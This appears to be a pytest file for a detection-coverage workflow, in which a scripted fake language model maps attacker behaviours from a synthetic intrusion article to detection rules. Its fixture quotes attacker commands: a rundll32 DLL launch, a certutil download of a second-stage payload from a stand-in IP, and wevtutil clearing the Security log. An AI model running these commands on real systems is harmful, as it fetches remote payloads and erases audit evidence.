"""The seeded coverage workflow, run by the real worker with a scripted model against the synthetic catalog."""

from pathlib import Path

import pytest

from app import worker
from app.llm.client import LLMError
from app.models import Article, Source
from tests.fakes import ScriptedLLM
from tests.test_workflow_skills_api import seed
from tests.test_workflows_api import run_worker_once

ARTICLE = (Path(__file__).parent / "fixtures" / "articles" / "lantern-intrusion.txt").read_text(encoding="utf-8")
BEHAVIOURS = {"behaviours": [
    {"summary": "rundll32 loads a DLL from C:\\Users\\Public", "quote": "rundll32.exe C:\\Users\\Public\\lnt.dll,StartW",
     "techniques": ["T1218.011"], "platform": "windows"},
    {"summary": "certutil downloads a second stage", "techniques": ["T1105"], "platform": "windows",
     "quote": "certutil.exe -urlcache -split -f http://203.0.113.77/a/stage2.bin C:\\ProgramData\\upd\\stage2.bin"},
    {"summary": "wevtutil clears the Security log", "quote": "wevtutil cl Security", "techniques": ["T1070.001"],
     "platform": "windows"},
]}


@pytest.fixture
def lantern(db_session) -> Article:
    source = Source(slug="synthetic", name="Synthetic", url="https://s.example.com/", rss_url="https://s.example.com/feed",
                    active=False, check_frequency_seconds=3600, config={}, origin="user")
    db_session.add(source)
    db_session.flush()
    row = Article(source_id=source.id, url="https://s.example.com/lantern", title="Lantern Moth", content_text=ARTICLE,
                  content_hash="1" * 64, word_count=500)
    db_session.add(row)
    db_session.commit()
    return row


def judged(verdict, *rules, reason="r"):
    return {"verdict": verdict, "reason": reason, "rules": [{"id": i, "coverage": c, "reason": "why"} for i, c in rules]}


def test_coverage_is_judged_per_behaviour_checked_and_rolled_up_and_a_failed_judgement_can_be_retried(
        db_client, db_session, lantern, monkeypatch, test_settings):
    seed(db_session, test_settings)
    llm = ScriptedLLM()
    llm.queue("ExtractBehavioursOutput", BEHAVIOURS)
    llm.queue("JudgeCoverageOutput",
              judged("covered", ("DET-0005", "full")),
              LLMError("The model refused to answer."),
              judged("covered", ("DET-9999", "full")))  # a rule it was never shown
    monkeypatch.setattr(worker, "build_llm_client", lambda settings: llm)
    run_id = db_client.post("/api/workflows/article-coverage/runs", json={"input": {"article_id": lantern.id}}).json()["id"]

    run_worker_once(monkeypatch, test_settings)

    run = db_client.get(f"/api/workflow-runs/{run_id}").json()
    assert (run["status"], run["error"]) == ("partially_succeeded", None)
    judge_inputs = [call["user"] for call in llm.calls if call["schema"] == "JudgeCoverageOutput"]
    assert "DET-0005" in judge_inputs[0] and "DET-0018" in judge_inputs[2]  # tagged T1070.001, asked as T1685.005
    report = next(step for step in run["steps"] if step["step_id"] == "report")["output"]
    assert report["counts"] == {"covered": 1, "partially_covered": 0, "not_covered": 1, "not_assessed": 1}
    first, second, third = report["behaviours"]
    assert (first["verdict"], [r["id"] for r in first["rules"]], first["rules"][0]["title"]) == (
        "covered", ["DET-0005"], "Rundll32 loading a DLL from a user-writable folder")
    assert (second["verdict"], second["reason"]) == (
        "not_assessed", "Step 'judge' failed: The model refused to answer.")
    assert (third["verdict"], third["dropped_rules"], third["techniques"]) == ("not_covered", ["DET-9999"], ["T1685.005"])
    assert third["adjusted"].startswith("Judged covered, but it cited no rule")
    assert {t["id"]: t["verdict"] for t in report["techniques"]} == {
        "T1105": "not_assessed", "T1218.011": "covered", "T1685.005": "not_covered"}

    llm.queue("JudgeCoverageOutput", judged("partially_covered", ("DET-0008", "partial")))
    rerun = db_client.post(f"/api/workflow-runs/{run_id}/rerun").json()
    run_worker_once(monkeypatch, test_settings)

    again = db_client.get(f"/api/workflow-runs/{rerun['id']}").json()
    assert again["status"] == "succeeded"
    assert [call["schema"] for call in llm.calls].count("JudgeCoverageOutput") == 4  # only the failed one again
    report = next(step for step in again["steps"] if step["step_id"] == "report")["output"]
    assert report["counts"] == {"covered": 1, "partially_covered": 1, "not_covered": 1, "not_assessed": 0}
